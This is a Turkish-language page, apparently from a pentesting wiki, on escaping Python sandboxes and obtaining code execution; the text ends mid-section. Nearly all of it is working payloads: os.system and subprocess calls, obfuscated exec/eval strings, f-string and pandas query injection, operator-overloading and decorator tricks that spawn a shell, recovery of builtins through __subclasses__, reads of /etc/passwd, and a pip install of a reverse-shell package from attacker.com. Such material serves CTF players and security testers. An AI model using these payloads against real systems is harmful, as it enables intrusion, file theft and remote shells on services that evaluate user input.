# <span class="translation-source-anchor" id="bypass-python-sandboxes"></span>Python korumalı alanlarını aşma

{{#include ../../../banners/hacktricks-training.md}}

Python korumalı alanı korumalarını aşmak ve rastgele komutlar çalıştırmak için bazı yöntemler şunlardır.<sup>[[1]](#references)[[2]](#references)</sup>

{{#ref}}
js2py-sandbox-escape-cve-2024-28397.md
{{#endref}}


## <span class="translation-source-anchor" id="command-execution-libraries"></span>Komut Çalıştırma Kitaplıkları

Bilmeniz gereken ilk şey, önceden içe aktarılmış bir kitaplıkla doğrudan kod çalıştırıp çalıştıramayacağınız veya aşağıdaki kitaplıklardan herhangi birini içe aktarıp aktaramayacağınızdır:

```python
os.system("ls")
os.popen("ls").read()
commands.getstatusoutput("ls")
commands.getoutput("ls")
commands.getstatus("file/path")
subprocess.call("ls", shell=True)
subprocess.Popen("ls", shell=True)
pty.spawn("ls")
pty.spawn("/bin/bash")
platform.os.system("ls")
pdb.os.system("ls")

#Import functions to execute commands
importlib.import_module("os").system("ls")
importlib.__import__("os").system("ls")
imp.load_source("os","/usr/lib/python3.8/os.py").system("ls")
imp.os.system("ls")
imp.sys.modules["os"].system("ls")
sys.modules["os"].system("ls")
__import__("os").system("ls")
import os
from os import *

#Other interesting functions
open("/etc/passwd").read()
open('/var/www/html/input', 'w').write('123')

#In Python2.7
execfile('/usr/lib/python2.7/os.py')
system('ls')
```

_**aç**_ ve _**oku**_ işlevlerinin Python korumalı alanında **dosyaları okumak** ve **biraz kod yazmak** için yararlı olabileceğini unutmayın sanal alanı **atlatmak** için **çalıştırabileceğin**

> [!CAUTION] > **Python2 input()** işlevi, program çökmeden önce Python kodu çalıştırmaya olanak tanır.

Python önce **kitaplıkları geçerli dizinden yüklemeye çalışır** (aşağıdaki komut, Python'ın modülleri nereden yüklediğini yazdırır): `python3 -c 'import sys; print(sys.path)'`

![Python korumalı alanlarını aşma - Komut Çalıştırma Kitaplıkları: Python önce kitaplıkları geçerli dizinden yüklemeye çalışır (aşağıdaki komut, Python'ın modülleri nereden yüklediğini yazdırır...](<../../../images/image (559).png>)

## <span class="translation-source-anchor" id="bypass-pickle-sandbox-with-the-default-installed-python-packages"></span>Varsayılan olarak yüklü Python paketleriyle pickle korumalı alanını aşma

### <span class="translation-source-anchor" id="default-packages"></span>Varsayılan paketler

Burada **önceden yüklenmiş paketlerin listesini** bulabilirsiniz: [https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html](https://docs.qubole.com/en/latest/user-guide/package-management/pkgmgmt-preinstalled-packages.html)\
Bir pickle aracılığıyla Python ortamına sistemde yüklü **herhangi bir kitaplığı içe aktarabileceğinizi** unutmayın.\
Örneğin, aşağıdaki pickle yüklendiğinde pip kitaplığını içe aktarır:

```python
#Note that here we are importing the pip library so the pickle is created correctly
#however, the victim doesn't even need to have the library installed to execute it
#the library is going to be loaded automatically

import pickle, os, base64, pip
class P(object):
    def __reduce__(self):
        return (pip.main,(["list"],))

print(base64.b64encode(pickle.dumps(P(), protocol=0)))
```

pickle'ın nasıl çalıştığı hakkında daha fazla bilgi için şuraya bakın: [https://checkoway.net/musings/pickle/](https://checkoway.net/musings/pickle/).<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="pip-package"></span>Pip paketi

**@isHaacK** tarafından paylaşılan yöntem

`pip` veya `pip.main()` erişiminiz varsa rastgele bir paket yükleyip şu çağrıyla ters bağlantılı kabuk elde edebilirsiniz:

```bash
pip install http://attacker.com/Rerverse.tar.gz
pip.main(["install", "http://attacker.com/Rerverse.tar.gz"])
```

Ters bağlantılı kabuk oluşturmak için paketi buradan indirebilirsiniz. Kullanmadan önce **sıkıştırmasını açmanız, `setup.py` dosyasını değiştirmeniz ve ters bağlantılı kabuk için IP adresinizi girmeniz** gerektiğini unutmayın:

{{#file}}
Reverse.tar (1).gz
{{#endfile}}

> [!TIP]
> Bu paketin adı `Reverse`. Ancak, ters bağlantılı kabuktan çıktığınızda kurulumun geri kalanının başarısız olması için özel olarak hazırlanmıştır; böylece ayrıldığınızda sunucuda **ek bir Python paketi kurulu bırakmamış** olursunuz.

## <span class="translation-source-anchor" id="python-expression-evaluation-probe"></span>Python ifade değerlendirme sondası

Bir girdinin Python ifadesi olarak değerlendirildiği anlaşılıyorsa, zararsız bir `str()` çağrısı sonucun olduğu gibi yansıtılmak yerine çalıştırıldığını doğrulamaya yardımcı olabilir. Tırnakları enjeksiyon bağlamına göre uyarlayın:<sup>[[19]](#references)</sup>

```python
"+str(True)+"  # If True is printed, the expression was evaluated.
```

Bu sondayı tek başına, rastgele ifadelerin veya işletim sistemi komutlarının çalıştırılabildiğinin kanıtı olarak değerlendirmeyin; hedef yalnızca kısıtlı bir ifade dilini destekliyor olabilir.

İlgili web giriş noktaları: [sunucu taraflı şablon enjeksiyonu](../../../pentesting-web/ssti-server-side-template-injection/README.md) ve [serileştirme kaldırma](../../../pentesting-web/deserialization/README.md).

## <span class="translation-source-anchor" id="eval-ing-python-code"></span>Python kodunu eval etme

> [!WARNING]
> exec'in çok satırlı dizelere ve ";" karakterine izin verdiğini, ancak eval'in vermediğini unutmayın (walrus operatörünü kontrol edin)

Belirli karakterler yasaksa kısıtlamayı **atlatmak** için **hex/octal/B64** gösterimini kullanabilirsiniz:

```python
exec("print('RCE'); __import__('os').system('ls')") #Using ";"
exec("print('RCE')\n__import__('os').system('ls')") #Using "\n"
eval("__import__('os').system('ls')") #Eval doesn't allow ";"
eval(compile('print("hello world"); print("heyy")', '<stdin>', 'exec')) #This way eval accept ";"
__import__('timeit').timeit("__import__('os').system('ls')",number=1)
#One liners that allow new lines and tabs
eval(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
exec(compile('def myFunc():\n\ta="hello word"\n\tprint(a)\nmyFunc()', '<stdin>', 'exec'))
```

```python
#Octal
exec("\137\137\151\155\160\157\162\164\137\137\50\47\157\163\47\51\56\163\171\163\164\145\155\50\47\154\163\47\51")
#Hex
exec("\x5f\x5f\x69\x6d\x70\x6f\x72\x74\x5f\x5f\x28\x27\x6f\x73\x27\x29\x2e\x73\x79\x73\x74\x65\x6d\x28\x27\x6c\x73\x27\x29")
#Base64
exec('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='.decode("base64")) #Only python2
exec(__import__('base64').b64decode('X19pbXBvcnRfXygnb3MnKS5zeXN0ZW0oJ2xzJyk='))
```

### <span class="translation-source-anchor" id="f-string-re-evaluation-sinks"></span>F-string'leri yeniden değerlendirme açıkları

Yaygın olan bir başka hata da **saldırganın denetimindeki verileri bir dizenin içine ekleyip ardından bu dizeyi f-string olarak değerlendirmektir**. Bu, Jinja/SSTI **değildir** ; Python yorumlayıcısı, ikinci değerlendirme adımında `{...}` içine yerleştirilen her şeyi çalıştırır:<sup>[[10]](#references)</sup>

```python
def template(first, last, gender):
    text = f"Patient {first} {last} ({gender})"
    return eval(f"f'''{text}'''")
```

```python
s = "2+3"
eval(f"f'''{s}'''")
# '2+3'

s = "{2+3}"
eval(f"f'''{s}'''")
# '5'
```

Süslü parantezlere, tırnak işaretlerine, noktalara, alt çizgilere ve parantezlere izin veriliyorsa, aşağıdaki gibi bir yük genellikle komut çalıştırmayı sağlar:

```python
{__import__("os").popen("id").read()}
```

Boşluklar veya kabuk meta karakterleri filtreleniyorsa komutu Base64 ile sarıp ifade içinde çözün:

```python
{__import__("os").popen(__import__("base64").b64decode("aWQK").decode()).read()}
```

İşe yarar arama örüntüleri:

- `eval(f"f'''{user_input}'''")`
- `eval(f'f"{user_input}"')`
- Kullanıcı verileriyle şablon oluşturan ve ardından yeniden oluşturulan dize üzerinde `eval`, `exec` veya `compile` çağıran kod
- Karakterleri regex'lerle doğrularken `{}` ve tırnak işaretlerine yine de izin veren XML/JSON işleyicileri

Açık, `request.data` üzerinden ham XML/byte ayrıştıran bir Flask uç noktasının arkasındaysa `curl -d` komutunun varsayılan olarak `application/x-www-form-urlencoded` kullandığını ve bunun `request.data`'yı boş bırakabileceğini unutmayın. Bunun yerine **form olmayan** bir içerik türü kullanın:

```bash
curl http://127.0.0.1:54321/addPatient \
  -X POST \
  -H 'Content-Type: application/xml' \
  -d '<patient><firstname>a</firstname><lastname>b</lastname><sender_app>app</sender_app><timestamp>1</timestamp><birth_date>01/01/2000</birth_date><gender>{2+3}</gender></patient>'
```

### <span class="translation-source-anchor" id="other-libraries-that-allow-to-eval-python-code"></span>Python kodunu eval etmeye izin veren diğer kütüphaneler

```python
#Pandas
import pandas as pd
df = pd.read_csv("currency-rates.csv")
df.query('@__builtins__.__import__("os").system("ls")')
df.query("@pd.io.common.os.popen('ls').read()")
df.query("@pd.read_pickle('http://0.0.0.0:6334/output.exploit')")

# The previous options work but others you might try give the error:
# Only named functions are supported
# Like:
df.query("@pd.annotations.__class__.__init__.__globals__['__builtins__']['eval']('print(1)')")
```

PDF oluşturucularındaki gerçek dünyadan bir korumalı alan değerlendiricisi kaçışı örneğine de bakın:

- ReportLab/xhtml2pdf üçlü köşeli ayraç [[[...]]] ifade değerlendirmesi → RCE (CVE-2023-33733). Bu açık, değerlendirilen öznitelikler üzerinden function.__globals__ ve os.system'e erişmek için rl_safe_eval'i kötüye kullanır (örneğin, yazı tipi rengi) ve oluşturma işleminin sorunsuz sürmesi için geçerli bir değer döndürür.<sup>[[7]](#references)[[8]](#references)[[9]](#references)</sup>

{{#ref}}
reportlab-xhtml2pdf-triple-brackets-expression-evaluation-rce-cve-2023-33733.md
{{#endref}}

## <span class="translation-source-anchor" id="operators-and-short-tricks"></span>Operatörler ve kısa yollar

```python
# walrus operator allows generating variable inside a list
## everything will be executed in order
## From https://ur4ndom.dev/posts/2020-06-29-0ctf-quals-pyaucalc/
[a:=21,a*2]
[y:=().__class__.__base__.__subclasses__()[84]().load_module('builtins'),y.__import__('signal').alarm(0), y.exec("import\x20os,sys\nclass\x20X:\n\tdef\x20__del__(self):os.system('/bin/sh')\n\nsys.modules['pwnd']=X()\nsys.exit()", {"__builtins__":y.__dict__})]
## This is very useful for code injected inside "eval" as it doesn't support multiple lines or ";"
```

## <span class="translation-source-anchor" id="structural-pattern-matching-as-an-implicit-attribute-read"></span>Örtük öznitelik okuması olarak yapısal örüntü eşleştirme

Python 3.10 ve sonrasında bir sınıf örüntüsü önce `isinstance(subject, Class)` denetimini yapar. Konumsal bir örüntüde Python, konumları `Class.__match_args__` üzerinden eşler ve bu öznitelikleri dahili olarak özneden okur.<sup>[[18]](#references)</sup>

Yalnızca `ast.Attribute` okumalarını veya `getattr()` çağrılarını reddeden bir AST filtresi bu `ast.MatchClass` yolunu gözden kaçırabilir. Bunun için `match/case` kullanımına izin verilmesi ve `__match_args__` değeri değiştirilebilen eşleşen bir sınıf gerekir; incelenen nesne aynı kısıtlamayı uygulayan bir proxy ile sarılmışsa bu bir atlatma yöntemi değildir.<sup>[[17]](#references)</sup>

Örneğin, erişime açılan yerleşik öğelerde `__build_class__` bulunmasa bile `namedtuple()` değiştirilebilir bir sınıf sağlayabilir. Dunder dizelerinin değişmez değerleri filtreleniyorsa adı çalışma zamanında oluşturun. Aşağıdaki örüntü, gönderilen öznitelik söz dizimi üzerinden okumadan `__reduce_ex__` öğesini alır; bildirilen korumalı alanda 4. protokol, yeniden oluşturma tarifinin ilk öğesi olarak gerçek Python işlevi `copyreg.__newobj__`'i verdi.<sup>[[17]](#references)</sup>

```python
from collections import namedtuple

def dunder(name):
    return chr(95)*2 + name + chr(95)*2

Record = namedtuple("Record", "value")
Record.__match_args__ = (dunder("reduce_ex"),)
match Record(1):
    case Record(reduce_method):
        function = reduce_method(4)[0]
print(function)  # <function __newobj__ ...>
```

İkinci bir sınıf örüntüsü, `__globals__` öğesini okuyabilmeden önce bu gerçek işlevle eşleşmelidir. Bildirilen `_safe_type()` ikamesi, `type(lambda: None)` için **değiştirilebilir bir işlev türü vekili** döndürdü; buna rağmen işlev örneği denetiminden geçti. Yalnızca bu güvenli olmayan vekil davranışı sayesinde aşağıdaki devam, özgün `__builtins__` sözlüğünü ve sözlükteki `__import__` girdisini açığa çıkarabilir; gerçek, değiştirilemez işlev türü bu şekilde değiştirilemez. Sonraki içe aktarma ve komut yürütme ilkelleri için [yerleşiklerin geri alınması](#builtins) bölümüne bakın.<sup>[[17]](#references)</sup>

```python
FunctionProxy = type(lambda: None)  # vulnerable sandbox's replacement type()
FunctionProxy.__match_args__ = (dunder("globals"),)
match function:
    case FunctionProxy(module_globals):
        real_builtins = module_globals[dunder("builtins")]
        importer = real_builtins[dunder("import")]
```

## <span class="translation-source-anchor" id="bypassing-protections-through-encodings-utf-7"></span>Kodlamalarla korumaları aşma (UTF-7)

[**Bu yazıda**](https://blog.arkark.dev/2022/11/18/seccon-en/#misc-latexipy) UFT-7, görünüşte yalıtılmış bir alanda keyfî Python kodu yüklemek ve çalıştırmak için kullanılıyor:<sup>[[11]](#references)</sup>

```python
assert b"+AAo-".decode("utf_7") == "\n"

payload = """
# -*- coding: utf_7 -*-
def f(x):
    return x
    #+AAo-print(open("/flag.txt").read())
""".lstrip()
```

`raw_unicode_escape` ve `unicode_escape` gibi başka kodlamalar kullanılarak da aşmak mümkündür.

## <span class="translation-source-anchor" id="python-execution-without-calls"></span>Çağrı yapmadan Python çalıştırma

**Çağrı yapmanıza izin vermeyen** bir Python hapishanesindeyseniz, yine de **keyfî işlevleri ve kodu** ve **komutları** çalıştırmanın bazı yolları vardır.

### <span class="translation-source-anchor" id="rce-with-decorators"></span>[süsleyicilerle](https://docs.python.org/3/glossary.html#term-decorator) RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
@exec
@input
class X:
    pass

# The previous code is equivalent to:
class X:
    pass
X = input(X)
X = exec(X)

# So just send your python code when prompted and it will be executed


# Another approach without calling input:
@eval
@'__import__("os").system("sh")'.format
class _:pass
```

### <span class="translation-source-anchor" id="rce-creating-objects-and-overloading"></span>Nesneler oluşturma ve aşırı yüklemeyle RCE

Bir **sınıf tanımlayabilir** ve o sınıftan bir **nesne oluşturabilir** seniz, **farklı yöntemler yazabilir/üzerine yazabilirsiniz** ve bu yöntemler **onları doğrudan çağırmanız** **gerekmeksizin** **tetiklenebilen** .

#### <span class="translation-source-anchor" id="rce-with-custom-classes"></span>Özel sınıflarla RCE

Bazı **sınıf yöntemlerini** (_mevcut sınıf yöntemlerinin üzerine yazarak veya yeni bir sınıf oluşturarak_), doğrudan çağırmadan **tetiklendiklerinde** **keyfî kod çalıştıracak** şekilde değiştirebilirsiniz.

```python
# This class has 3 different ways to trigger RCE without directly calling any function
class RCE:
    def __init__(self):
        self += "print('Hello from __init__ + __iadd__')"
    __iadd__ = exec #Triggered when object is created
    def __del__(self):
        self -= "print('Hello from __del__ + __isub__')"
    __isub__ = exec #Triggered when object is created
    __getitem__ = exec #Trigerred with obj[<argument>]
    __add__ = exec #Triggered with obj + <argument>

# These lines abuse directly the previous class to get RCE
rce = RCE() #Later we will see how to create objects without calling the constructor
rce["print('Hello from __getitem__')"]
rce + "print('Hello from __add__')"
del rce

# These lines will get RCE when the program is over (exit)
sys.modules["pwnd"] = RCE()
exit()

# Other functions to overwrite
__sub__ (k - 'import os; os.system("sh")')
__mul__ (k * 'import os; os.system("sh")')
__floordiv__ (k // 'import os; os.system("sh")')
__truediv__ (k / 'import os; os.system("sh")')
__mod__ (k % 'import os; os.system("sh")')
__pow__ (k**'import os; os.system("sh")')
__lt__ (k < 'import os; os.system("sh")')
__le__ (k <= 'import os; os.system("sh")')
__eq__ (k == 'import os; os.system("sh")')
__ne__ (k != 'import os; os.system("sh")')
__ge__ (k >= 'import os; os.system("sh")')
__gt__ (k > 'import os; os.system("sh")')
__iadd__ (k += 'import os; os.system("sh")')
__isub__ (k -= 'import os; os.system("sh")')
__imul__ (k *= 'import os; os.system("sh")')
__ifloordiv__ (k //= 'import os; os.system("sh")')
__idiv__ (k /= 'import os; os.system("sh")')
__itruediv__ (k /= 'import os; os.system("sh")') (Note that this only works when from __future__ import division is in effect.)
__imod__ (k %= 'import os; os.system("sh")')
__ipow__ (k **= 'import os; os.system("sh")')
__ilshift__ (k<<= 'import os; os.system("sh")')
__irshift__ (k >>= 'import os; os.system("sh")')
__iand__ (k = 'import os; os.system("sh")')
__ior__ (k |= 'import os; os.system("sh")')
__ixor__ (k ^= 'import os; os.system("sh")')
```

#### <span class="translation-source-anchor" id="crating-objects-with-metaclasses"></span>Nesneleri [met sınıflarla](https://docs.python.org/3/reference/datamodel.html#metaclasses) oluşturma

Met sınıfların yapmamıza olanak tanıdığı temel şey, hedef sınıfı met sınıf olarak kullanan yeni bir sınıf oluşturarak **kurucuyu doğrudan çağırmadan bir sınıfın örneğini oluşturmaktır** .<sup>[[15]](#references)</sup>

```python
# Code from https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/ and fixed
# This will define the members of the "subclass"
class Metaclass(type):
    __getitem__ = exec # So Sub[string] will execute exec(string)
# Note: Metaclass.__class__ == type

class Sub(metaclass=Metaclass): # That's how we make Sub.__class__ == Metaclass
    pass # Nothing special to do

Sub['import os; os.system("sh")']

## You can also use the tricks from the previous section to get RCE with this object
```

#### <span class="translation-source-anchor" id="creating-objects-with-exceptions"></span>İstisnalarla nesne oluşturma

Bir **istisna tetiklendiğinde** , kurucuyu doğrudan çağırmanıza gerek kalmadan **Exception** türünde bir nesne **oluşturulur** (şu kişiden alınmış bir numara: [**@\_nag0mez**](https://mobile.twitter.com/_nag0mez)):

```python
class RCE(Exception):
    def __init__(self):
        self += 'import os; os.system("sh")'
    __iadd__ = exec #Triggered when object is created
raise RCE #Generate RCE object


# RCE with __add__ overloading and try/except + raise generated object
class Klecko(Exception):
  __add__ = exec

try:
  raise Klecko
except Klecko as k:
  k + 'import os; os.system("sh")' #RCE abusing __add__

## You can also use the tricks from the previous section to get RCE with this object
```

### <span class="translation-source-anchor" id="more-rce"></span>Daha fazla RCE

```python
# From https://ur4ndom.dev/posts/2022-07-04-gctf-treebox/
# If sys is imported, you can sys.excepthook and trigger it by triggering an error
class X:
    def __init__(self, a, b, c):
        self += "os.system('sh')"
    __iadd__ = exec
sys.excepthook = X
1/0 #Trigger it

# From https://github.com/google/google-ctf/blob/master/2022/sandbox-treebox/healthcheck/solution.py
# The interpreter will try to import an apt-specific module to potentially
# report an error in ubuntu-provided modules.
# Therefore the __import__ functions are overwritten with our RCE
class X():
  def __init__(self, a, b, c, d, e):
    self += "print(open('flag').read())"
  __iadd__ = eval
__builtins__.__import__ = X
{}[1337]
```

### <span class="translation-source-anchor" id="read-file-with-builtins-help--license"></span>Yerleşik help ve license ile dosya okuma

```python
__builtins__.__dict__["license"]._Printer__filenames=["flag"]
a = __builtins__.help
a.__class__.__enter__ = __builtins__.__dict__["license"]
a.__class__.__exit__ = lambda self, *args: None
with (a as b):
    pass
```

## <span class="translation-source-anchor" id="builtins"></span>Yerleşikler

- [**Python 2'nin yerleşik işlevleri**](https://docs.python.org/2/library/functions.html)
- [**Python 3'ün yerleşik işlevleri**](https://docs.python.org/3/library/functions.html)

**`__builtins__`** nesnesine erişebiliyorsanız kütüphaneleri içe aktarabilirsiniz (son bölümde gösterilen başka bir dize gösterimini de burada kullanabileceğinizi unutmayın):

```python
__builtins__.__import__("os").system("ls")
__builtins__.__dict__['__import__']("os").system("ls")
```

### <span class="translation-source-anchor" id="no-builtins"></span>Builtins Olmadan

`__builtins__` yoksa hiçbir şeyi içe aktaramaz, hatta dosyaları okuyup yazamazsınız; çünkü **tüm genel işlevler** (`open`, `import`, `print` gibi) **yüklenmemiştir**.\
Ancak **python varsayılan olarak belleğe birçok modül yükler**. Bu modüller zararsız görünebilir, ancak bazıları içlerinde **tehlikeli işlevler de içe aktarır** ve bu işlevler **keyfi kod yürütme** elde etmek için kullanılabilir.<sup>[[4]](#references)[[5]](#references)</sup>

Aşağıdaki örneklerde, içlerindeki **tehlikeli** **işlevlere** **erişmek** için yüklenmiş olan bu "**zararsız**" modüllerden bazılarının nasıl **kötüye kullanılabileceğini** gözlemleyebilirsiniz.

**Python2**

```python
#Try to reload __builtins__
reload(__builtins__)
import __builtin__

# Read recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/etc/passwd').read()
# Write recovering <type 'file'> in offset 40
().__class__.__bases__[0].__subclasses__()[40]('/var/www/html/input', 'w').write('123')

# Execute recovering __import__ (class 59s is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59]()._module.__builtins__['__import__']('os').system('ls')
# Execute (another method)
().__class__.__bases__[0].__subclasses__()[59].__init__.__getattribute__("func_globals")['linecache'].__dict__['os'].__dict__['system']('ls')
# Execute recovering eval symbol (class 59 is <class 'warnings.catch_warnings'>)
().__class__.__bases__[0].__subclasses__()[59].__init__.func_globals.values()[13]["eval"]("__import__('os').system('ls')")

# Or you could obtain the builtins from a defined function
get_flag.__globals__['__builtins__']['__import__']("os").system("ls")
```

#### Python3

```python
# Obtain builtins from a globally defined function
# https://docs.python.org/3/library/functions.html
help.__call__.__builtins__ # or __globals__
license.__call__.__builtins__ # or __globals__
credits.__call__.__builtins__ # or __globals__
print.__self__
dir.__self__
globals.__self__
len.__self__
__build_class__.__self__

# Obtain the builtins from a defined function
get_flag.__globals__['__builtins__']

# Get builtins from loaded classes
[ x.__init__.__globals__ for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__) and "builtins" in x.__init__.__globals__ ][0]["builtins"]
```

[**Aşağıda daha büyük bir işlev**](#recursive-search-of-builtins-globals) verilmiştir; **builtins** öğelerini bulabileceğiniz onlarca/**yüzlerce** **yeri** bulmak için kullanabilirsiniz.

#### <span class="translation-source-anchor" id="python2-and-python3"></span>Python2 ve Python3

```python
# Recover __builtins__ and make everything easier
__builtins__= [x for x in (1).__class__.__base__.__subclasses__() if x.__name__ == 'catch_warnings'][0]()._module.__builtins__
__builtins__["__import__"]('os').system('ls')
```

### <span class="translation-source-anchor" id="builtins-payloads"></span>Builtins yükleri

```python
# Possible payloads once you have found the builtins
__builtins__["open"]("/etc/passwd").read()
__builtins__["__import__"]("os").system("ls")
# There are lots of other payloads that can be abused to execute commands
# See them below
```

## <span class="translation-source-anchor" id="globals-and-locals"></span>Globals ve locals

**`globals`** ve **`locals`** öğelerini denetlemek, nelere erişebileceğinizi anlamanın iyi bir yoludur.

```python
>>> globals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}
>>> locals()
{'__name__': '__main__', '__doc__': None, '__package__': None, '__loader__': <class '_frozen_importlib.BuiltinImporter'>, '__spec__': None, '__annotations__': {}, '__builtins__': <module 'builtins' (built-in)>, 'attr': <module 'attr' from '/usr/local/lib/python3.9/site-packages/attr.py'>, 'a': <class 'importlib.abc.Finder'>, 'b': <class 'importlib.abc.MetaPathFinder'>, 'c': <class 'str'>, '__warningregistry__': {'version': 0, ('MetaPathFinder.find_module() is deprecated since Python 3.4 in favor of MetaPathFinder.find_spec() (available since 3.4)', <class 'DeprecationWarning'>, 1): True}, 'z': <class 'str'>}

# Obtain globals from a defined function
get_flag.__globals__

# Obtain globals from an object of a class
class_obj.__init__.__globals__

# Obtaining globals directly from loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x) ]
[<class 'function'>]

# Obtaining globals from __init__ of loaded classes
[ x for x in ''.__class__.__base__.__subclasses__() if "__globals__" in dir(x.__init__) ]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
# Without the use of the dir() function
[ x for x in ''.__class__.__base__.__subclasses__() if "wrapper" not in str(x.__init__)]
[<class '_frozen_importlib._ModuleLock'>, <class '_frozen_importlib._DummyModuleLock'>, <class '_frozen_importlib._ModuleLockManager'>, <class '_frozen_importlib.ModuleSpec'>, <class '_frozen_importlib_external.FileLoader'>, <class '_frozen_importlib_external._NamespacePath'>, <class '_frozen_importlib_external._NamespaceLoader'>, <class '_frozen_importlib_external.FileFinder'>, <class 'zipimport.zipimporter'>, <class 'zipimport._ZipImportResourceReader'>, <class 'codecs.IncrementalEncoder'>, <class 'codecs.IncrementalDecoder'>, <class 'codecs.StreamReaderWriter'>, <class 'codecs.StreamRecoder'>, <class 'os._wrap_close'>, <class '_sitebuiltins.Quitter'>, <class '_sitebuiltins._Printer'>, <class 'types.DynamicClassAttribute'>, <class 'types._GeneratorWrapper'>, <class 'warnings.WarningMessage'>, <class 'warnings.catch_warnings'>, <class 'reprlib.Repr'>, <class 'functools.partialmethod'>, <class 'functools.singledispatchmethod'>, <class 'functools.cached_property'>, <class 'contextlib._GeneratorContextManagerBase'>, <class 'contextlib._BaseExitStack'>, <class 'sre_parse.State'>, <class 'sre_parse.SubPattern'>, <class 'sre_parse.Tokenizer'>, <class 're.Scanner'>, <class 'rlcompleter.Completer'>, <class 'dis.Bytecode'>, <class 'string.Template'>, <class 'cmd.Cmd'>, <class 'tokenize.Untokenizer'>, <class 'inspect.BlockFinder'>, <class 'inspect.Parameter'>, <class 'inspect.BoundArguments'>, <class 'inspect.Signature'>, <class 'bdb.Bdb'>, <class 'bdb.Breakpoint'>, <class 'traceback.FrameSummary'>, <class 'traceback.TracebackException'>, <class '__future__._Feature'>, <class 'codeop.Compile'>, <class 'codeop.CommandCompiler'>, <class 'code.InteractiveInterpreter'>, <class 'pprint._safe_key'>, <class 'pprint.PrettyPrinter'>, <class '_weakrefset._IterationGuard'>, <class '_weakrefset.WeakSet'>, <class 'threading._RLock'>, <class 'threading.Condition'>, <class 'threading.Semaphore'>, <class 'threading.Event'>, <class 'threading.Barrier'>, <class 'threading.Thread'>, <class 'subprocess.CompletedProcess'>, <class 'subprocess.Popen'>]
```

[**Aşağıda daha büyük bir işlev**](#recursive-search-of-builtins-globals) verilmiştir; **globals** öğelerini bulabileceğiniz onlarca/**yüzlerce** **yeri** bulmak için kullanabilirsiniz.

## <span class="translation-source-anchor" id="discover-arbitrary-execution"></span>Keyfi Kod Yürütmeyi Keşfetme

Burada, **yüklenmiş daha tehlikeli işlevlerin nasıl kolayca keşfedilebileceğini** açıklamak ve daha güvenilir istismar yöntemleri önermek istiyorum.

#### <span class="translation-source-anchor" id="accessing-subclasses-with-bypasses"></span>Alt sınıflara atlatma yöntemleriyle erişme

Bu tekniğin en hassas yönlerinden biri, **temel alt sınıflara erişebilmektir**. Önceki örneklerde bu, `''.__class__.__base__.__subclasses__()` kullanılarak yapılıyordu, ancak **başka olası yollar** da vardır:

```python
#You can access the base from mostly anywhere (in regular conditions)
"".__class__.__base__.__subclasses__()
[].__class__.__base__.__subclasses__()
{}.__class__.__base__.__subclasses__()
().__class__.__base__.__subclasses__()
(1).__class__.__base__.__subclasses__()
bool.__class__.__base__.__subclasses__()
print.__class__.__base__.__subclasses__()
open.__class__.__base__.__subclasses__()
defined_func.__class__.__base__.__subclasses__()

#You can also access it without "__base__" or "__class__"
# You can apply the previous technique also here
"".__class__.__bases__[0].__subclasses__()
"".__class__.__mro__[1].__subclasses__()
"".__getattribute__("__class__").mro()[1].__subclasses__()
"".__getattribute__("__class__").__base__.__subclasses__()

# This can be useful in case it is not possible to make calls (therefore using decorators)
